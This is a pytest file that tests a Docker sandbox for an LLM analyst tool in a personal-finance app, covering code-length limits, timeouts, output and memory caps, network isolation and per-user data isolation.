    assert "chart" in result_of(events, "p1")["result"]
    assert "0.07" in _tool_message_text(llm.requests[-1])  # the report keeps the tool's figure


def test_run_python_rejects_code_over_4000_chars(auth_client, llm, docker) -> None:
    llm.turns = via("ask_analyst", [tool_turn("run_python", {"code": "x" * 4001}, call_id="p1")],
                    text_turn("ok"))  # fmt: skip
    events = send(auth_client, "Wykres")[1]
    assert result_of(events, "p1")["status"] == "error"
    assert not docker.runs()


def test_timeout_is_a_failed_call_with_the_reason_and_the_container_is_killed(
    auth_client, llm, docker, db
) -> None:
    docker.outputs = ["timeout"]
    llm.turns = via("ask_analyst", _chart_turns("while True: pass")[:-1], text_turn("ok"))
    events = send(auth_client, "Wykres")[1]
    res = result_of(events, "p1")
    assert res["status"] == "error" and "Przekroczono limit czasu" in json.dumps(
        res["result"], ensure_ascii=False
    )
    assert docker.kills and docker.kills[0][-1].startswith("stocky-run-")
    assert docker.kills[0][-1] in " ".join(docker.runs()[0])
    assert docker.popen_killed  # the local `docker run` process is killed too
    assert _chart_rows(db) == []
    assert one(events, "done")["status"] == "complete"


def test_stdout_over_the_cap_is_a_failed_call_and_the_container_is_killed(
    auth_client, llm, docker, db
) -> None:
    docker.outputs = ["big"]
    llm.turns = via("ask_analyst", _chart_turns("print('x' * 10**7)")[:-1], text_turn("ok"))
    res = result_of(send(auth_client, "Wykres")[1], "p1")
    assert res["status"] == "error"
    assert "Wynik programu jest za duży" in json.dumps(res["result"], ensure_ascii=False)
    assert docker.kills and docker.kills[0][-1].startswith("stocky-run-")
    assert _chart_rows(db) == []


def test_oom_kill_is_a_failed_call_with_the_memory_reason(auth_client, llm, docker) -> None:
    docker.outputs = ["oom"]
    llm.turns = via("ask_analyst", _chart_turns("x = 1")[:-1], text_turn("ok"))
    res = result_of(send(auth_client, "Wykres")[1], "p1")
    assert res["status"] == "error"
    assert "Przekroczono limit pamięci" in json.dumps(res["result"], ensure_ascii=False)


# --- add-analyst-sandbox: real container (needs Docker and `make sandbox-image`) ---


def _real_sandbox_ready() -> bool:
    try:
        import subprocess

        from coffer.advisor import sandbox

        tag = sandbox.image_tag()
        done = subprocess.run(
            ["docker", "image", "inspect", f"stockatoo-sandbox:{tag}"],
            capture_output=True,
            timeout=5,
        )
        return done.returncode == 0
    except Exception:
        return False


needs_docker = pytest.mark.skipif(
    not _real_sandbox_ready(), reason="needs Docker and the image (make sandbox-image)"
)


@pytest.fixture
def real_sandbox():
    _reset_sandbox_cache()
    yield
    _reset_sandbox_cache()


def _run_real(client, llm, code: str) -> dict:
    llm.turns = via("ask_analyst", [tool_turn("run_python", {"code": code}, call_id="p1")],
                    text_turn("ok"))  # fmt: skip
    return result_of(send(client, "Wykres")[1], "p1")


@pytest.mark.docker
@needs_docker
def test_real_program_cannot_reach_the_network(auth_client, llm, real_sandbox) -> None:
    code = (
        "import socket\n"
        "try:\n"
        "    socket.create_connection(('1.1.1.1', 53), timeout=3)\n"
        "    print('CONNECTED')\n"
        "except OSError as e:\n"
        "    print('BLOCKED')\n"
    )
    res = _run_real(auth_client, llm, code)
    assert "BLOCKED" in res["result"]["text"] and "CONNECTED" not in res["result"]["text"]


@pytest.mark.docker
@needs_docker
def test_real_endless_loop_is_stopped_after_about_20_seconds(
    auth_client, llm, real_sandbox
) -> None:
    started = time.monotonic()
    res = _run_real(auth_client, llm, "while True:\n    pass")
    assert time.monotonic() - started < 40
    assert res["status"] == "error"
    assert "Przekroczono limit czasu" in json.dumps(res["result"], ensure_ascii=False)


@pytest.mark.docker
@needs_docker
def test_real_memory_hog_is_stopped(auth_client, llm, real_sandbox) -> None:
    res = _run_real(
        auth_client, llm, "b = bytearray(b'x' * 900_000_000)\nc = bytes(b)\nprint(len(c))"
    )
    assert res["status"] == "error"
    assert "Przekroczono limit pamięci" in json.dumps(res["result"], ensure_ascii=False)


@pytest.mark.docker
@needs_docker
def test_real_program_sees_only_this_users_transactions(
    auth_client, llm, real_sandbox, db, user, make_user, category_id
) -> None:
    other = make_user(email="inny@example.com")
    food = category_id("Jedzenie")
    add_tx(db, user, dt.date(2026, 10, 7), "-12.34", food)
    add_tx(db, other, dt.date(2026, 10, 8), "-99.99", food)
    code = "import stocky\nprint(stocky.data.transactions().to_string())"
    res = _run_real(auth_client, llm, code)
    assert res["status"] == "ok"
    assert "12.34" in res["result"]["text"] and "99.99" not in res["result"]["text"]
